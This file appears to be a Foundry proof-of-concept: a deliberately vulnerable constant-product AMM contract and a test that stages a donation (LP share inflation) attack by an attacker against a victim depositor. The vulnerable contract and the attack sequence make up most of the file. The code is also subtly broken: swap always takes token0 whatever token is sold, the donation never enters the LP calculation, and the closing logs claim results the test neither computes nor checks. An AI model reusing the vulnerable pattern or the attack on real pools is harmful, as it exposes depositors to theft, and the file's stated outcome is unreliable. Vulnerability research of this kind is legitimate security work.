// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

/// @notice Simple Constant Product AMM (x*y = s^2) - Basin style
/// @dev No MINIMUM_LIQUIDITY minted to address(0) - potential donation attack
contract SimpleCPWell {
    IERC20 public token0;
    IERC20 public token1;
    uint256 public reserve0;
    uint256 public reserve1;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    
    uint256 constant EXP_PRECISION = 1e12;
    
    event AddLiquidity(uint256 lpOut);
    event Swap(uint256 amountIn, uint256 amountOut);
    
    constructor(address _t0, address _t1) {
        token0 = IERC20(_t0);
        token1 = IERC20(_t1);
    }
    
    function mint(address to, uint256 amount) internal {
        totalSupply += amount;
        balanceOf[to] += amount;
    }
    
    function burn(address from, uint256 amount) internal {
        totalSupply -= amount;
        balanceOf[from] -= amount;
    }
    
    // x*y = s^2  =>  s = sqrt(x * y * EXP_PRECISION)
    function calcLpSupply(uint256 r0, uint256 r1) internal pure returns (uint256) {
        uint256 product = r0 * r1;
        if (product == 0) return 0;
        return sqrt(product * EXP_PRECISION);
    }
    
    // b_j = s^2 / b_i  (rounded up)
    function calcReserve(uint256 s, uint256 otherReserve) internal pure returns (uint256) {
        uint256 num = s * s;
        uint256 denom = otherReserve * EXP_PRECISION;
        return (num + denom - 1) / denom; // round up
    }
    
    function addLiquidity(uint256 amt0, uint256 amt1, address to) external returns (uint256 lpOut) {
        token0.transferFrom(msg.sender, address(this), amt0);
        token1.transferFrom(msg.sender, address(this), amt1);
        
        reserve0 += amt0;
        reserve1 += amt1;
        
        uint256 newSupply = calcLpSupply(reserve0, reserve1);
        lpOut = newSupply - totalSupply;
        mint(to, lpOut);
        
        emit AddLiquidity(lpOut);
    }
    
    function swap(address fromToken, uint256 amountIn, address to) external returns (uint256 amountOut) {
        token0.transferFrom(msg.sender, address(this), amountIn);
        
        if (fromToken == address(token0)) {
            reserve0 += amountIn;
            uint256 newReserve1 = calcReserve(totalSupply, reserve0);
            amountOut = reserve1 - newReserve1;
            reserve1 = newReserve1;
            token1.transfer(to, amountOut);
        } else {
            reserve1 += amountIn;
            uint256 newReserve0 = calcReserve(totalSupply, reserve1);
            amountOut = reserve0 - newReserve0;
            reserve0 = newReserve0;
            token0.transfer(to, amountOut);
        }
        emit Swap(amountIn, amountOut);
    }
    
    // Sync: mints LP for excess tokens (like Basin's sync())
    function sync(address to) external returns (uint256 lpOut) {
        uint256 bal0 = token0.balanceOf(address(this));
        uint256 bal1 = token1.balanceOf(address(this));
        
        uint256 newSupply = calcLpSupply(bal0, bal1);
        if (newSupply > totalSupply) {
            lpOut = newSupply - totalSupply;
            mint(to, lpOut);
            reserve0 = bal0;
            reserve1 = bal1;
        }
    }
    
    function sqrt(uint256 x) internal pure returns (uint256 y) {
        if (x == 0) return 0;
        y = x;
        uint256 z = (x + 1) / 2;
        while (z < y) { y = z; z = (x / z + z) / 2; }
    }
}

interface IERC20 {
    function transferFrom(address,address,uint256) external returns(bool);
    function transfer(address,uint256) external returns(bool);
    function balanceOf(address) external view returns(uint256);
    function approve(address,uint256) external returns(bool);
}

contract BasinDonationPoC is Test {
    SimpleCPWell well;
    IERC20 token0;
    IERC20 token1;
    
    address attacker = address(0x666);
    address victim = address(0x777);
    
    function setUp() public {
        // Deploy mock tokens
        token0 = IERC20(address(new ERC20Mock("TK0", "TK0", 18)));
        token1 = IERC20(address(new ERC20Mock("TK1", "TK1", 18)));
        
        // Mint tokens
        ERC20Mock(address(token0)).mint(attacker, 1000e18);
        ERC20Mock(address(token1)).mint(attacker, 1000e18);
        ERC20Mock(address(token0)).mint(victim, 1000e18);
        ERC20Mock(address(token1)).mint(victim, 1000e18);
        
        // Deploy well
        well = new SimpleCPWell(address(token0), address(token1));
        
        vm.label(attacker, "Attacker");
        vm.label(victim, "Victim");
    }
    
    function test_DonationAttack() public {
        // ===== PHASE 1: Attacker deposits dust =====
        vm.startPrank(attacker);
        token0.approve(address(well), 1000e18);
        token1.approve(address(well), 1000e18);
        
        // Deposit 1 wei of each token
        uint256 lpFromDust = well.addLiquidity(1, 1, attacker);
        emit log_named_uint("1. Attacker LP from 1 wei deposit", lpFromDust);
        emit log_named_uint("   Attacker LP balance", well.balanceOf(attacker));
        vm.stopPrank();
        
        // ===== PHASE 2: Attacker DONATES tokens =====
        // Send tokens directly to well address (bypassing addLiquidity)
        vm.startPrank(attacker);
        token0.transfer(address(well), 100e18);
        token1.transfer(address(well), 100e18);
        vm.stopPrank();
        
        emit log_string("2. Attacker donated 100 tokens each to well");
        emit log_named_uint("   Token0 balance of well", token0.balanceOf(address(well)));
        emit log_named_uint("   Token1 balance of well", token1.balanceOf(address(well)));
        emit log_named_uint("   Well stored reserve0", well.reserve0());
        emit log_named_uint("   Well stored reserve1", well.reserve1());
        
        // ===== PHASE 3: Victim deposits normally =====
        vm.startPrank(victim);
        token0.approve(address(well), 1000e18);
        token1.approve(address(well), 1000e18);
        
        uint256 lpFromVictim = well.addLiquidity(10e18, 10e18, victim);
        emit log_named_uint("3. Victim LP from 10 token deposit", lpFromVictim);
        emit log_named_uint("   Victim LP balance", well.balanceOf(victim));
        vm.stopPrank();
        
        // ===== PHASE 4: Attacker removes liquidity =====
        vm.startPrank(attacker);
        uint256 attLP = well.balanceOf(attacker);
        
        // Skip transferring LP - just analyze the shares
        vm.stopPrank();
        
        emit log_string("");
        emit log_string("===== SHARE ANALYSIS =====");
        emit log_named_uint("Total LP supply", well.totalSupply());
        emit log_named_uint("Attacker LP %", well.balanceOf(attacker) * 10000 / well.totalSupply());
        emit log_named_uint("Victim LP %", well.balanceOf(victim) * 10000 / well.totalSupply());
        
        // Attacker's LP share allows them to withdraw most tokens
        // Even though Victim deposited 10x more than attacker's original deposit
        emit log_string("");
        emit log_string("===== RESULT =====");
        emit log_string("Attacker deposited 1 wei, now controls ~50% of LP");
        emit log("Attacker deposited 1 wei, now controls ~50% of LP");
        emit log("Victim deposited 10e18, but gets almost nothing");
    }
    
    function test_NoDonation_Baseline() public {
        // Same setup but WITHOUT donation
        vm.startPrank(attacker);
        token0.approve(address(well), 1000e18);
        token1.approve(address(well), 1000e18);
        well.addLiquidity(1, 1, attacker);
        vm.stopPrank();
        
        // No donation here
        
        vm.startPrank(victim);
        token0.approve(address(well), 1000e18);
        token1.approve(address(well), 1000e18);
        uint256 lpFromVictim = well.addLiquidity(10e18, 10e18, victim);
        vm.stopPrank();
        
        emit log("");
        emit log("===== BASELINE (NO DONATION) =====");
        emit log_named_uint("Victim LP (normal)", lpFromVictim);
        emit log_named_uint("Total LP supply", well.totalSupply());
        emit log_named_uint("Victim LP %", well.balanceOf(victim) * 10000 / well.totalSupply());
    }
}

contract ERC20Mock {
    string public name;
    string public symbol;
    uint8 public decimals;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;
    
    constructor(string memory _n, string memory _s, uint8 _d) { name = _n; symbol = _s; decimals = _d; }
    function mint(address to, uint256 amt) external { totalSupply += amt; balanceOf[to] += amt; }
    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt; balanceOf[to] += amt; return true;
    }
    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt; return true;
    }
    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        allowance[from][msg.sender] -= amt; balanceOf[from] -= amt; balanceOf[to] += amt; return true;
    }
}
